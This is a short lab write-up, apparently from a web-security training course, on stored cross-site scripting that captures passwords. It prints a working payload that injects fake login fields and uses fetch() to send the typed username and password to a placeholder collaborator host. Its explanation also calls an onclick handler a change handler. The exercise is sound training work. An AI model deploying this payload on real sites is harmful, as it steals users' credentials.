# Lab 23 — XSS: Exploiting cross-site scripting to capture passwords

**Level:** Practitioner | **Status:** Solved

## Payload

```
<input name=username id=username> <input type=password name=password onclick="if(this.value.length)fetch('COLLABORATOR-URL',{method:'POST',mode:'no-cors',body:username.value+':'+this.value})">
```

## Why it worked

Same stored-XSS/Collaborator pattern as the previous lab, targeting credentials instead: injects two fake form fields directly into the actual login page (where stored comments render inline on this lab). The password field's change handler exfiltrates `username:password` together once the simulated victim (the admin) types real credentials into the fake fields, believing it's the genuine login form.

---

[← Lab 22](./lab-22.md) · [All XSS labs](./README.md) · [Lab 24 →](./lab-24.md)
